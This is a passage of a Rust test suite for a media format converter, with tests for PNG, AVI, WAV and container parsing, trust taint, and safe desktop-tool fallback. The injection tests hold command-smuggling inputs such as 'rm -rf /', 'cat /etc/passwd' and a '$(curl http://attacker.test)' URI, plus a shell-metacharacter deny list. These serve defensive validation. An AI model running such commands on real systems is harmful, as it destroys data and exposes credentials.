        b"P6\n0 1\n255\n".as_slice(),
        b"P6\n1 0\n255\n",
        b"P6\n4097 1\n255\n",
        b"P6\n999999 999999\n255\n",
    ] {
        let req = ConversionRequest::new(MediaFormat::Ppm, MediaFormat::RawRgba, ppm.to_vec());
        assert!(matches!(
            converter.convert(&req),
            Err(ConversionError::InvalidDimensions { .. })
        ));
    }

    // Corrupted PNGs: bad signature, truncated, corrupted IHDR CRC, corrupted IDAT CRC,
    // corrupted Adler-32, non-stored deflate block, missing IEND, zero/oversized IHDR dimensions.
    let valid_png = encode_test_png(&converter, 2, 2, make_rgba_image(2, 2, true));

    let mut bad_sig = valid_png.clone();
    bad_sig[0] ^= 0xFF;
    let mut bad_ihdr_crc = valid_png.clone();
    bad_ihdr_crc[32] ^= 0x01;
    let mut bad_idat_crc = valid_png.clone();
    let len = bad_idat_crc.len();
    bad_idat_crc[len - 13] ^= 0x01; // byte inside IDAT CRC
    let mut truncated = valid_png.clone();
    truncated.truncate(20);

    // Crafted PNG with 0x0 dimensions and valid IHDR CRC.
    let mut zero_dim_png = PNG_SIGNATURE.to_vec();
    let mut zero_ihdr = [0u8; 13];
    zero_ihdr[8] = 8;
    zero_ihdr[9] = 6;
    push_png_chunk(&mut zero_dim_png, b"IHDR", &zero_ihdr);
    push_png_chunk(&mut zero_dim_png, b"IEND", &[]);
    assert!(matches!(
        converter.convert(&ConversionRequest::new(
            MediaFormat::Png,
            MediaFormat::RawRgba,
            zero_dim_png,
        )),
        Err(ConversionError::InvalidDimensions {
            width: 0,
            height: 0,
            ..
        })
    ));

    // Crafted PNG with 4097x4097 bomb dimensions and valid IHDR CRC.
    let mut bomb_png = PNG_SIGNATURE.to_vec();
    let mut bomb_ihdr = [0u8; 13];
    bomb_ihdr[0..4].copy_from_slice(&(MAX_IMAGE_DIMENSION + 1).to_be_bytes());
    bomb_ihdr[4..8].copy_from_slice(&(MAX_IMAGE_DIMENSION + 1).to_be_bytes());
    bomb_ihdr[8] = 8;
    bomb_ihdr[9] = 6;
    push_png_chunk(&mut bomb_png, b"IHDR", &bomb_ihdr);
    push_png_chunk(&mut bomb_png, b"IEND", &[]);
    assert!(matches!(
        converter.convert(&ConversionRequest::new(
            MediaFormat::Png,
            MediaFormat::RawRgba,
            bomb_png,
        )),
        Err(ConversionError::InvalidDimensions { .. })
    ));

    // Crafted PNG with invalid zlib preset dictionary flag and valid chunk CRCs.
    let mut bad_zlib_png = PNG_SIGNATURE.to_vec();
    let mut ok_ihdr = [0u8; 13];
    ok_ihdr[0..4].copy_from_slice(&1u32.to_be_bytes());
    ok_ihdr[4..8].copy_from_slice(&1u32.to_be_bytes());
    ok_ihdr[8] = 8;
    ok_ihdr[9] = 6;
    push_png_chunk(&mut bad_zlib_png, b"IHDR", &ok_ihdr);
    // CMF=0x78, FLG=0xBB (FDICT=1, (0x78*256+0xBB)%31 == 0)
    push_png_chunk(&mut bad_zlib_png, b"IDAT", &[0x78, 0xBB, 0, 0, 0, 0]);
    push_png_chunk(&mut bad_zlib_png, b"IEND", &[]);

    for bad_png in [bad_sig, bad_ihdr_crc, bad_idat_crc, truncated, bad_zlib_png] {
        assert!(matches!(
            converter.convert(&ConversionRequest::new(
                MediaFormat::Png,
                MediaFormat::RawRgba,
                bad_png,
            )),
            Err(ConversionError::MalformedInput(_))
        ));
    }

    // Tight max_output_bytes cap rejects valid PNG whose decoded RGBA exceeds output budget.
    let tight = BidirectionalFormatConverter::with_limits(ConversionLimits {
        max_output_bytes: 8,
        ..ConversionLimits::default()
    });
    assert!(matches!(
        tight.convert(&ConversionRequest::new(
            MediaFormat::Png,
            MediaFormat::RawRgba,
            valid_png,
        )),
        Err(ConversionError::OutputTooLarge { .. })
    ));
}

// ===========================================================================
// 5. PFS1 <-> AviPng (RIFF/AVI MPNG) Round-Trips & Container Fuzzing
// ===========================================================================

#[test]
fn pfs1_avi_png_multi_frame_round_trip_and_odd_length_padding() {
    let converter = BidirectionalFormatConverter::new();
    let frame1 = encode_test_png(&converter, 3, 2, make_rgba_image(3, 2, true));
    let mut frame2 = encode_test_png(&converter, 3, 2, make_rgba_image(3, 2, false));
    // Ensure at least one frame has odd byte length to exercise RIFF 2-byte chunk padding.
    if frame2.len().is_multiple_of(2) {
        // Append an odd-sized ancillary chunk before IEND? Simpler: check parity with a 1x1 PNG.
        let alt = encode_test_png(&converter, 1, 1, vec![1, 2, 3, 255]);
        if !alt.len().is_multiple_of(2) {
            frame2 = alt;
        }
    }

    let pfs1 = build_pfs1_container(3, 2, 15, &[&frame1, &frame2], 4);

    // PFS1 -> AviPng
    let avi_res = converter
        .convert(&ConversionRequest::new(
            MediaFormat::PngFrameSequence,
            MediaFormat::AviPng,
            pfs1,
        ))
        .expect("PFS1 -> AviPng must succeed");
    assert_eq!(&avi_res.output_bytes[0..4], b"RIFF");
    assert_eq!(&avi_res.output_bytes[8..12], b"AVI ");
    assert_eq!(avi_res.metadata.width, Some(3));
    assert_eq!(avi_res.metadata.height, Some(2));
    assert_eq!(avi_res.metadata.fps, Some(15));
    assert_eq!(avi_res.metadata.frame_count, Some(2));

    // AviPng -> PFS1 (via ConversionDirection::Reverse)
    let mut rev_req = ConversionRequest::new(
        MediaFormat::PngFrameSequence,
        MediaFormat::AviPng,
        avi_res.output_bytes.clone(),
    );
    rev_req.direction = ConversionDirection::Reverse;
    let back_pfs = converter
        .convert(&rev_req)
        .expect("Reverse AviPng -> PFS1 must succeed");
    assert_eq!(back_pfs.source_format, MediaFormat::AviPng);
    assert_eq!(back_pfs.target_format, MediaFormat::PngFrameSequence);
    assert!(back_pfs.output_bytes.starts_with(PFS_MAGIC));

    let extracted_pfs = converter
        .extract_frames(&MediaFormat::PngFrameSequence, &back_pfs.output_bytes)
        .expect("extract_frames from round-tripped PFS1");
    let extracted_avi = converter
        .extract_frames(&MediaFormat::AviPng, &avi_res.output_bytes)
        .expect("extract_frames from AviPng");
    assert_eq!(extracted_pfs.len(), 2);
    assert_eq!(extracted_avi.len(), 2);
    assert_eq!(extracted_pfs[0].png_bytes, frame1);
    assert_eq!(extracted_pfs[1].png_bytes, frame2);
    assert_eq!(extracted_avi[0].png_bytes, frame1);
    assert_eq!(extracted_avi[1].png_bytes, frame2);
}

#[test]
fn pfs1_and_avi_reject_malformed_truncated_overflow_and_zero_frame_containers() {
    let converter = BidirectionalFormatConverter::new();

    // 1. PFS1 corrupted magic, unsupported version, truncated header, zero/overflow dimensions,
    //    oversized payload_len (u32::MAX), non-PNG frame payload, zero frames -> Png.
    let mut bad_version = build_pfs1_container(2, 2, 10, &[], 0);
    bad_version[4..6].copy_from_slice(&2u16.to_le_bytes());

    let zero_frames_pfs = build_pfs1_container(2, 2, 10, &[], 0);
    assert!(matches!(
        converter.convert(&ConversionRequest::new(
            MediaFormat::PngFrameSequence,
            MediaFormat::Png,
            zero_frames_pfs,
        )),
        Err(ConversionError::MalformedInput(_))
    ));

    // PFS1 with u32::MAX frame payload length (integer overflow / OOB defense).
    let mut overflow_pfs = Vec::new();
    overflow_pfs.extend_from_slice(PFS_MAGIC);
    overflow_pfs.extend_from_slice(&1u16.to_le_bytes());
    overflow_pfs.extend_from_slice(&10u16.to_le_bytes());
    overflow_pfs.extend_from_slice(&2u32.to_le_bytes());
    overflow_pfs.extend_from_slice(&2u32.to_le_bytes());
    overflow_pfs.extend_from_slice(&1u32.to_le_bytes());
    overflow_pfs.extend_from_slice(&0u32.to_le_bytes());
    overflow_pfs.extend_from_slice(&[0u8; 32]); // timestamps + hashes
    overflow_pfs.extend_from_slice(&2u32.to_le_bytes()); // frame width
    overflow_pfs.extend_from_slice(&2u32.to_le_bytes()); // frame height
    overflow_pfs.extend_from_slice(&0u32.to_le_bytes()); // som_marker_count
    overflow_pfs.extend_from_slice(&u32::MAX.to_le_bytes()); // payload_len overflow

    // PFS1 with non-PNG frame payload.
    let non_png_pfs = build_pfs1_container(2, 2, 10, &[b"NOT_A_PNG_PAYLOAD"], 0);

    for bad_pfs in [
        b"NOPE".to_vec(),
        b"PFS1\x01\x00".to_vec(),
        bad_version,
        overflow_pfs,
        non_png_pfs,
    ] {
        assert!(matches!(
            converter.convert(&ConversionRequest::new(
                MediaFormat::PngFrameSequence,
                MediaFormat::AviPng,
                bad_pfs,
            )),
            Err(ConversionError::MalformedInput(_))
        ));
    }

    // PFS1 with 0x0 or u32::MAX dimensions -> InvalidDimensions.
    for (w, h) in [(0u32, 2u32), (2, 0), (u32::MAX, u32::MAX)] {
        let mut bad_dim = Vec::new();
        bad_dim.extend_from_slice(PFS_MAGIC);
        bad_dim.extend_from_slice(&1u16.to_le_bytes());
        bad_dim.extend_from_slice(&10u16.to_le_bytes());
        bad_dim.extend_from_slice(&w.to_le_bytes());
        bad_dim.extend_from_slice(&h.to_le_bytes());
        bad_dim.extend_from_slice(&0u32.to_le_bytes());
        bad_dim.extend_from_slice(&0u32.to_le_bytes());
        assert!(matches!(
            converter.convert(&ConversionRequest::new(
                MediaFormat::PngFrameSequence,
                MediaFormat::AviPng,
                bad_dim,
            )),
            Err(ConversionError::InvalidDimensions { .. })
        ));
    }

    // 2. AVI malformed containers: bad magic, oversized RIFF length, u32::MAX chunk length,
    //    missing MPNG stream, zero-frame AVI -> Png.
    let png = encode_test_png(&converter, 2, 2, make_rgba_image(2, 2, true));
    let valid_avi = converter
        .convert(&ConversionRequest::new(
            MediaFormat::Png,
            MediaFormat::AviPng,
            png,
        ))
        .expect("Png -> AviPng")
        .output_bytes;

    // Corrupt MPNG fourcc to H264 in both strh and strf.
    let mut non_mpng_avi = valid_avi.clone();
    for i in 0..non_mpng_avi.len().saturating_sub(4) {
        if &non_mpng_avi[i..i + 4] == b"MPNG" {
            non_mpng_avi[i..i + 4].copy_from_slice(b"H264");
        }
    }

    // Corrupt RIFF length to u32::MAX.
    let mut overflow_avi = valid_avi.clone();
    overflow_avi[4..8].copy_from_slice(&u32::MAX.to_le_bytes());

    // Corrupt 00dc frame PNG magic inside AVI.
    let mut bad_frame_avi = valid_avi.clone();
    if let Some(pos) = bad_frame_avi.windows(8).position(|w| w == PNG_SIGNATURE) {
        bad_frame_avi[pos] = 0x00;
    }

    // Zero-frame AVI converted from empty PFS1 -> AviPng, then AviPng -> Png must fail.
    let empty_avi = converter
        .convert(&ConversionRequest::new(
            MediaFormat::PngFrameSequence,
            MediaFormat::AviPng,
            build_pfs1_container(2, 2, 10, &[], 0),
        ))
        .expect("0-frame PFS1 -> AviPng")
        .output_bytes;
    assert!(matches!(
        converter.convert(&ConversionRequest::new(
            MediaFormat::AviPng,
            MediaFormat::Png,
            empty_avi,
        )),
        Err(ConversionError::MalformedInput(_))
    ));

    for bad_avi in [
        b"RIFF\x04\x00\x00\x00WAVE".to_vec(),
        b"NOPE\x04\x00\x00\x00AVI ".to_vec(),
        valid_avi[..24].to_vec(),
        non_mpng_avi,
        overflow_avi,
        bad_frame_avi,
    ] {
        assert!(matches!(
            converter.convert(&ConversionRequest::new(
                MediaFormat::AviPng,
                MediaFormat::PngFrameSequence,
                bad_avi,
            )),
            Err(ConversionError::MalformedInput(_))
        ));
    }
}

// ===========================================================================
// 6. Wav PCM Header Validation & Adversarial Chunk Rejection
// ===========================================================================

#[test]
fn wav_pcm_valid_profiles_and_metadata_json_extraction() {
    let converter = BidirectionalFormatConverter::new();

    for (rate, channels, bits) in [
        (MIN_WAV_SAMPLE_RATE, 1u16, 8u16),
        (44_100, 2, 16),
        (48_000, 2, 24),
        (MAX_WAV_SAMPLE_RATE, MAX_WAV_CHANNELS, 32),
    ] {
        let block_align = usize::from(channels) * usize::from(bits / 8);
        let pcm = vec![0x5Au8; block_align * 4];
        let wav = encode_wav_pcm(rate, channels, bits, &pcm, ConversionLimits::default())
            .expect("valid WAV params must encode");

        let parsed = decode_wav_pcm(&wav, ConversionLimits::default()).expect("valid WAV decodes");
        assert_eq!(parsed.header.audio_format, 1);
        assert_eq!(parsed.header.sample_rate, rate);
        assert_eq!(parsed.header.channels, channels);
        assert_eq!(parsed.header.bits_per_sample, bits);
        assert_eq!(parsed.pcm_data, pcm);

        // Wav -> Json metadata extraction.
        let json_res = converter
            .convert(&ConversionRequest::new(
                MediaFormat::Wav,
                MediaFormat::Json,
                wav,
            ))
            .expect("Wav -> Json must succeed");
        let hdr: WavHeader =
            serde_json::from_slice(&json_res.output_bytes).expect("valid WavHeader JSON");
        assert_eq!(hdr, parsed.header);
    }
}

#[test]
fn wav_pcm_rejects_truncated_bad_magic_non_pcm_invalid_params_and_oversized_chunks() {
    let valid_wav = encode_wav_pcm(44_100, 2, 16, &[0u8; 16], ConversionLimits::default())
        .expect("encode base WAV");

    // 1. Truncated (< 44 bytes)
    for len in [0usize, 12, 36, 43] {
        assert!(matches!(
            decode_wav_pcm(&valid_wav[..len], ConversionLimits::default()),
            Err(ConversionError::MalformedInput(_))
        ));
    }

    // 2. Invalid RIFF / WAVE magic
    let mut bad_riff = valid_wav.clone();
    bad_riff[0..4].copy_from_slice(b"RIFX");
    let mut bad_wave = valid_wav.clone();
    bad_wave[8..12].copy_from_slice(b"AVI ");

    // 3. Non-PCM audio format tags (3 = IEEE float, 6 = A-law, 7 = mu-law, 0xFFFE = Extensible)
    for fmt_tag in [0u16, 3, 6, 7, 0xFFFE] {
        let mut bad_fmt = valid_wav.clone();
        bad_fmt[20..22].copy_from_slice(&fmt_tag.to_le_bytes());
        assert!(matches!(
            decode_wav_pcm(&bad_fmt, ConversionLimits::default()),
            Err(ConversionError::MalformedInput(_))
        ));
    }

    // 4. Zero / out-of-range sample rate, zero / >MAX_WAV_CHANNELS channels, invalid bits_per_sample
    let mut zero_rate = valid_wav.clone();
    zero_rate[24..28].copy_from_slice(&0u32.to_le_bytes());
    let mut low_rate = valid_wav.clone();
    low_rate[24..28].copy_from_slice(&(MIN_WAV_SAMPLE_RATE - 1).to_le_bytes());
    let mut high_rate = valid_wav.clone();
    high_rate[24..28].copy_from_slice(&(MAX_WAV_SAMPLE_RATE + 1).to_le_bytes());
    let mut zero_ch = valid_wav.clone();
    zero_ch[22..24].copy_from_slice(&0u16.to_le_bytes());
    let mut too_many_ch = valid_wav.clone();
    too_many_ch[22..24].copy_from_slice(&(MAX_WAV_CHANNELS + 1).to_le_bytes());
    let mut bad_bits = valid_wav.clone();
    bad_bits[34..36].copy_from_slice(&12u16.to_le_bytes());

    // 5. Mismatched byte_rate / block_align
    let mut bad_byte_rate = valid_wav.clone();
    bad_byte_rate[28..32].copy_from_slice(&1234u32.to_le_bytes());
    let mut bad_block_align = valid_wav.clone();
    bad_block_align[32..34].copy_from_slice(&99u16.to_le_bytes());

    // 6. Oversized data chunk / RIFF length > buffer
    let mut oversized_data = valid_wav.clone();
    oversized_data[40..44].copy_from_slice(&u32::MAX.to_le_bytes());
    let mut oversized_riff = valid_wav.clone();
    oversized_riff[4..8].copy_from_slice(&u32::MAX.to_le_bytes());

    // 7. Unaligned PCM data (15 bytes for 16-bit stereo block_align=4)
    let mut unaligned = valid_wav.clone();
    unaligned.pop();
    let new_data_len = 15u32;
    unaligned[4..8].copy_from_slice(&(36u32 + new_data_len).to_le_bytes());
    unaligned[40..44].copy_from_slice(&new_data_len.to_le_bytes());

    for bad in [
        bad_riff,
        bad_wave,
        zero_rate,
        low_rate,
        high_rate,
        zero_ch,
        too_many_ch,
        bad_bits,
        bad_byte_rate,
        bad_block_align,
        oversized_data,
        oversized_riff,
        unaligned,
    ] {
        assert!(matches!(
            decode_wav_pcm(&bad, ConversionLimits::default()),
            Err(ConversionError::MalformedInput(_))
        ));
    }

    // 8. Oversized data chunk exceeding tight max_output_bytes returns OutputTooLarge.
    let tight = ConversionLimits {
        max_output_bytes: 8,
        ..ConversionLimits::default()
    };
    assert!(matches!(
        decode_wav_pcm(&valid_wav, tight),
        Err(ConversionError::OutputTooLarge { actual: 16, max: 8 })
    ));
}

// ===========================================================================
// 7. Monotonic Taint, Cross-Device Policy, Shell-Free Desktop Fallback & Caps
// ===========================================================================

#[test]
fn monotonic_taint_never_downgrades_or_upgrades_across_all_conversion_routes() {
    let converter = BidirectionalFormatConverter::new();
    let rgba = make_rgba_image(2, 2, true);
    let png = encode_test_png(&converter, 2, 2, rgba.clone());
    let wav =
        encode_wav_pcm(44_100, 1, 16, &[0u8; 8], ConversionLimits::default()).expect("encode wav");
    let pfs1 = build_pfs1_container(2, 2, 5, &[&png], 0);

    let cases: Vec<(MediaFormat, MediaFormat, Vec<u8>, MediaMetadata)> = vec![
        (
            MediaFormat::Markdown,
            MediaFormat::Html,
            b"# hi\n".to_vec(),
            MediaMetadata::default(),
        ),
        (
            MediaFormat::Html,
            MediaFormat::Markdown,
            b"<html><body><p>hi</p></body></html>".to_vec(),
            MediaMetadata::default(),
        ),
        (
            MediaFormat::Html,
            MediaFormat::PlainText,
            b"<html><body><p>hi</p></body></html>".to_vec(),
            MediaMetadata::default(),
        ),
        (
            MediaFormat::Json,
            MediaFormat::Csv,
            b"[{\"a\":\"1\"}]".to_vec(),
            MediaMetadata::default(),
        ),
        (
            MediaFormat::Csv,
            MediaFormat::Json,
            b"a\n1\n".to_vec(),
            MediaMetadata::default(),
        ),
        (
            MediaFormat::RawRgba,
            MediaFormat::Ppm,
            rgba,
            MediaMetadata {
                width: Some(2),
                height: Some(2),
                ..MediaMetadata::default()
            },
        ),
        (
            MediaFormat::Png,
            MediaFormat::RawRgba,
            png,
            MediaMetadata::default(),
        ),
        (
            MediaFormat::PngFrameSequence,
            MediaFormat::AviPng,
            pfs1,
            MediaMetadata::default(),
        ),
        (
            MediaFormat::Wav,
            MediaFormat::Json,
            wav,
            MediaMetadata::default(),
        ),
        (
            MediaFormat::ExternalMedia("mp4".to_owned()),
            MediaFormat::Wav,
            b"\x00\x00\x00\x18ftypisom".to_vec(),
            MediaMetadata::default(),
        ),
    ];

    for (src, dst, payload, metadata) in cases {
        let mut req = ConversionRequest::new(src.clone(), dst.clone(), payload);
        req.metadata = metadata;
        req.trust = TrustLevel::UntrustedWebContent;
        req.provenance = "https://untrusted.attacker.test/doc".to_owned();
        req.device_class = DeviceClass::Desktop;

        let res = converter
            .convert(&req)
            .unwrap_or_else(|e| panic!("route {src:?} -> {dst:?} failed: {e}"));
        assert_eq!(
            res.trust,
            TrustLevel::UntrustedWebContent,
            "taint must remain UntrustedWebContent for {src:?} -> {dst:?}"
        );
        assert_eq!(res.provenance, "https://untrusted.attacker.test/doc");
        let tainted = res.into_tainted_bytes();
        assert_eq!(tainted.trust(), TrustLevel::UntrustedWebContent);
        assert_eq!(tainted.provenance(), "https://untrusted.attacker.test/doc");
    }

    // 4-Channel Bundle monotonicity: even if a caller claims TrustedSystem or UserDirect when
    // unpacking an UntrustedWebContent bundle, trust must stay UntrustedWebContent.
    let mut pack_req = ConversionRequest::new(
        MediaFormat::Html,
        MediaFormat::FourChannelBundle,
        b"<html><body><p>untrusted</p></body></html>".to_vec(),
    );
    pack_req.trust = TrustLevel::UntrustedWebContent;
    let packed = converter.convert(&pack_req).expect("Html -> 4CB");
    assert_eq!(packed.trust, TrustLevel::UntrustedWebContent);

    for forged_trust in [
        TrustLevel::ExternalToolOutput,
        TrustLevel::UserDirect,
        TrustLevel::TrustedSystem,
    ] {
        for target in [
            MediaFormat::Markdown,
            MediaFormat::Html,
            MediaFormat::PlainText,
            MediaFormat::Json,
            MediaFormat::FourChannelBundle,
        ] {
            let mut unpack = ConversionRequest::new(
                MediaFormat::FourChannelBundle,
                target.clone(),
                packed.output_bytes.clone(),
            );
            unpack.trust = forged_trust;
            let unpacked = converter.convert(&unpack).expect("4CB unpack");
            assert_eq!(
                unpacked.trust,
                TrustLevel::UntrustedWebContent,
                "forged {forged_trust:?} must never upgrade bundle trust on target {target:?}"
            );
            if matches!(target, MediaFormat::FourChannelBundle | MediaFormat::Json) {
                let inner: NormalizedBundle =
                    serde_json::from_slice(&unpacked.output_bytes).expect("valid bundle JSON");
                assert_eq!(inner.trust, TrustLevel::UntrustedWebContent);
            }
        }
    }
}

#[test]
fn mobile_and_tablet_fail_closed_for_all_external_codec_routes() {
    let converter = BidirectionalFormatConverter::new();
    let external_pairs = [
        (
            MediaFormat::ExternalMedia("mp4".to_owned()),
            MediaFormat::Wav,
        ),
        (
            MediaFormat::Wav,
            MediaFormat::ExternalMedia("mp3".to_owned()),
        ),
        (
            MediaFormat::ExternalMedia("pdf".to_owned()),
            MediaFormat::Markdown,
        ),
        (
            MediaFormat::Png,
            MediaFormat::ExternalMedia("webp".to_owned()),
        ),
        (
            MediaFormat::ExternalMedia("docx".to_owned()),
            MediaFormat::ExternalMedia("pdf".to_owned()),
        ),
    ];

    for device_class in [DeviceClass::Phone, DeviceClass::Tablet] {
        assert!(device_class.is_mobile_or_tablet());
        for (src, dst) in &external_pairs {
            for direction in [ConversionDirection::Forward, ConversionDirection::Reverse] {
                let mut req = ConversionRequest::new(src.clone(), dst.clone(), vec![1, 2, 3, 4]);
                req.device_class = device_class;
                req.direction = direction;

                let err = converter
                    .convert(&req)
                    .expect_err("mobile/tablet must fail closed on external codecs");
                assert!(
                    matches!(
                        err,
                        ConversionError::MobileFallbackDenied {
                            device_class: dc,
                            ..
                        } if dc == device_class
                    ),
                    "expected MobileFallbackDenied on {device_class:?}, got {err:?}"
                );
            }
        }
    }

    // Verify lossless conversion with DeviceFormFactor.
    assert_eq!(
        DeviceClass::from(DeviceFormFactor::Phone),
        DeviceClass::Phone
    );
    assert_eq!(
        DeviceClass::from(DeviceFormFactor::Tablet),
        DeviceClass::Tablet
    );
    assert_eq!(
        DeviceClass::from(DeviceFormFactor::Desktop),
        DeviceClass::Desktop
    );
}

#[test]
fn desktop_fallback_produces_shell_free_argv_and_blocks_injection_and_untrusted_filenames() {
    let converter = BidirectionalFormatConverter::new();

    // 1. Verify pandoc, magick, and ffmpeg routes produce shell-free argv and NEVER interpolate
    //    untrusted metadata.filename or metadata.source_uri into suggested_argv.
    let routes = [
        (
            MediaFormat::ExternalMedia("docx".to_owned()),
            MediaFormat::Markdown,
            "pandoc",
        ),
        (
            MediaFormat::ExternalMedia("webp".to_owned()),
            MediaFormat::Png,
            "magick",
        ),
        (
            MediaFormat::ExternalMedia("mp4".to_owned()),
            MediaFormat::Wav,
            "ffmpeg",
        ),
    ];

    let poisoned_filename = "../../evil; rm -rf / && $(whoami) `id` | cat /etc/passwd.mp4";
    let poisoned_uri = "https://evil.test/$(curl http://attacker.test)";

    for (src, dst, expected_bin) in routes {
        let mut req = ConversionRequest::new(src, dst, vec![0x01, 0x02]);
        req.device_class = DeviceClass::Desktop;
        req.metadata.filename = Some(poisoned_filename.to_owned());
        req.metadata.source_uri = Some(poisoned_uri.to_owned());

        let res = converter.convert(&req).expect("desktop fallback succeeds");
        assert!(res.output_bytes.is_empty());
        assert_eq!(res.output_byte_count, 0);

        match res.route {
            ConversionRoute::RequiresDesktopConverterFallback {
                suggested_argv,
                reason,
            } => {
                assert_eq!(
                    suggested_argv.first().map(String::as_str),
                    Some(expected_bin)
                );
                assert!(reason.contains("HITL"));
                for arg in &suggested_argv {
                    assert!(
                        !matches!(
                            arg.as_str(),
                            "sh" | "bash" | "zsh" | "cmd" | "powershell" | "-c"
                        ),
                        "shell wrapper found in argv: {suggested_argv:?}"
                    );
                    for forbidden in [";", "|", "&&", "||", "$(", "`", "\n", "\r", "\0", ".."] {
                        assert!(
                            !arg.contains(forbidden),
                            "shell metacharacter {forbidden:?} found in arg {arg:?}"
                        );
                    }
                    assert!(
                        !arg.contains("rm -rf") && !arg.contains("whoami") && !arg.contains("evil"),
                        "untrusted filename/uri leaked into argv: {suggested_argv:?}"
                    );
                }
            }
            other => panic!("expected RequiresDesktopConverterFallback, got {other:?}"),
        }
    }

    // 2. Adversarial ExternalMedia identifiers containing metacharacters, spaces, control chars,
    //    path traversal, empty string, or >32 chars must be rejected even on Desktop.
    let injected_formats = [
        "mp4;rm -rf /",
        "mp4|sh",
        "mp4&&id",
        "mp4$(whoami)",
        "mp4`id`",
        "../mp4",
        "mp4\n--evil",
        "mp4\0null",
        "mp4 --flag",
        "",
        "   ",
    ];

    for bad_fmt in injected_formats {
        for as_source in [true, false] {
            let (src, dst) = if as_source {
                (
                    MediaFormat::ExternalMedia(bad_fmt.to_owned()),
                    MediaFormat::Wav,
                )
            } else {
                (
                    MediaFormat::Wav,
                    MediaFormat::ExternalMedia(bad_fmt.to_owned()),
                )
            };
            let mut req = ConversionRequest::new(src, dst, vec![1, 2, 3]);
            req.device_class = DeviceClass::Desktop;
            assert!(
                matches!(
                    converter.convert(&req),
                    Err(ConversionError::MalformedInput(_))
                ),
                "injected external format {bad_fmt:?} (as_source={as_source}) must be rejected"
            );
        }
    }

    let overlong_fmt = "x".repeat(MAX_EXTERNAL_FORMAT_LEN + 1);
    let mut overlong_req = ConversionRequest::new(
        MediaFormat::ExternalMedia(overlong_fmt),
        MediaFormat::Wav,
        vec![1],
    );
    overlong_req.device_class = DeviceClass::Desktop;
    assert!(matches!(
        converter.convert(&overlong_req),
        Err(ConversionError::MalformedInput(_))
    ));
}

#[test]
fn resource_limit_clamping_and_deterministic_zero_panic_fuzzing() {
    // 1. ConversionLimits::sanitized clamps excessive ceilings down to hard compile-time caps
    //    and clamps zero minimums up to 1.
    let extreme = ConversionLimits {
        max_input_bytes: usize::MAX,
        max_output_bytes: usize::MAX,
        max_dimension: u32::MAX,
        max_frames: usize::MAX,
        max_csv_rows: usize::MAX,
        max_csv_columns: usize::MAX,
    };
    let clamped = BidirectionalFormatConverter::with_limits(extreme).limits();
    assert_eq!(clamped.max_input_bytes, MAX_CONVERSION_INPUT_BYTES);
    assert_eq!(clamped.max_output_bytes, MAX_CONVERSION_OUTPUT_BYTES);
    assert_eq!(clamped.max_dimension, MAX_IMAGE_DIMENSION);
    assert_eq!(clamped.max_frames, MAX_MEDIA_FRAMES);
    assert_eq!(clamped.max_csv_rows, MAX_CSV_ROWS);
    assert_eq!(clamped.max_csv_columns, MAX_CSV_COLUMNS);

    let zeroed = ConversionLimits {
        max_input_bytes: 0,
        max_output_bytes: 0,
        max_dimension: 0,
        max_frames: 0,
        max_csv_rows: 0,
        max_csv_columns: 0,
    }
    .sanitized();
    assert_eq!(zeroed.max_dimension, 1);
    assert_eq!(zeroed.max_frames, 1);
    assert_eq!(zeroed.max_csv_rows, 1);
    assert_eq!(zeroed.max_csv_columns, 1);

    // 2. Deterministic byte fuzzing across binary & text parsers: must NEVER panic.
    let converter = BidirectionalFormatConverter::with_limits(ConversionLimits {
        max_input_bytes: 4096,
        max_output_bytes: 8192,
        max_dimension: 32,
        max_frames: 8,
        max_csv_rows: 64,
        max_csv_columns: 32,
    });
    let mut rng = SplitMix64::new(0xAD7E_5A11_C0DE_2026);
    let fuzz_routes = [
        (MediaFormat::Markdown, MediaFormat::Html),
        (MediaFormat::Html, MediaFormat::Markdown),
        (MediaFormat::Html, MediaFormat::PlainText),
        (MediaFormat::Json, MediaFormat::Csv),
        (MediaFormat::Csv, MediaFormat::Json),
        (MediaFormat::Ppm, MediaFormat::RawRgba),
        (MediaFormat::Png, MediaFormat::RawRgba),
        (MediaFormat::PngFrameSequence, MediaFormat::AviPng),
        (MediaFormat::AviPng, MediaFormat::PngFrameSequence),
        (MediaFormat::Wav, MediaFormat::Wav),
        (MediaFormat::FourChannelBundle, MediaFormat::Markdown),
    ];

    for _ in 0..120 {
        let mut payload = rng.gen_bytes(512);
        // Occasionally prepend valid container magic to reach deeper parser branches.
        let prefix: &[u8] = match rng.gen_range(8) {
            0 => &PNG_SIGNATURE,
            1 => PFS_MAGIC,
            2 => b"RIFF\x24\x00\x00\x00AVI ",
            3 => b"RIFF\x24\x00\x00\x00WAVE",
            4 => b"P6\n2 2\n255\n",
            _ => &[],
        };
        if !prefix.is_empty() {
            payload.splice(0..0, prefix.iter().copied());
        }

        let _ = MediaFormat::detect(&payload, Some("fuzz.bin"));
        let (src, dst) = &fuzz_routes[rng.gen_range(fuzz_routes.len())];
        let req = ConversionRequest::new(src.clone(), dst.clone(), payload);
        if let Ok(res) = converter.convert(&req) {
            // Whenever a fuzzed input happens to be valid, taint must still remain intact.
            assert_eq!(res.trust, TrustLevel::UntrustedWebContent);
            assert!(res.output_bytes.len() <= converter.limits().max_output_bytes);
        }
    }
}

#[test]
fn adversarial_markdown_non_heading_hash_lines_do_not_loop_or_oom() {
    let converter = BidirectionalFormatConverter::new();
    let cases = [
        ("#a", "<p>#a</p>"),
        ("#hashtag", "<p>#hashtag</p>"),
        ("#", "<h1></h1>"),
        ("#######", "<p>#######</p>"),
        ("##no-space", "<p>##no-space</p>"),
        ("# a", "<h1>a</h1>"),
    ];

    for (md, expected) in cases {
        let md_req = ConversionRequest::new(
            MediaFormat::Markdown,
            MediaFormat::Html,
            md.as_bytes().to_vec(),
        );
        let md_res = converter
            .convert(&md_req)
            .expect("Markdown -> Html must terminate in linear time");
        let md_html = String::from_utf8(md_res.output_bytes).expect("valid UTF-8");
        assert!(
            md_html.contains(expected),
            "Markdown -> Html for {md:?} should contain {expected:?}, got {md_html:?}"
        );
        assert!(
            !md_html.contains("<p></p>"),
            "Markdown -> Html for {md:?} must not emit empty paragraphs: {md_html:?}"
        );

        let to_bundle_req = ConversionRequest::new(
            MediaFormat::Markdown,
            MediaFormat::FourChannelBundle,
            md.as_bytes().to_vec(),
        );
        let bundle_bytes = converter
            .convert(&to_bundle_req)
            .expect("Markdown -> FourChannelBundle must succeed")
            .output_bytes;
        let bundle_req = ConversionRequest::new(
            MediaFormat::FourChannelBundle,
            MediaFormat::Html,
            bundle_bytes,
        );
        let bundle_res = converter
            .convert(&bundle_req)
            .expect("FourChannelBundle -> Html must terminate in linear time");
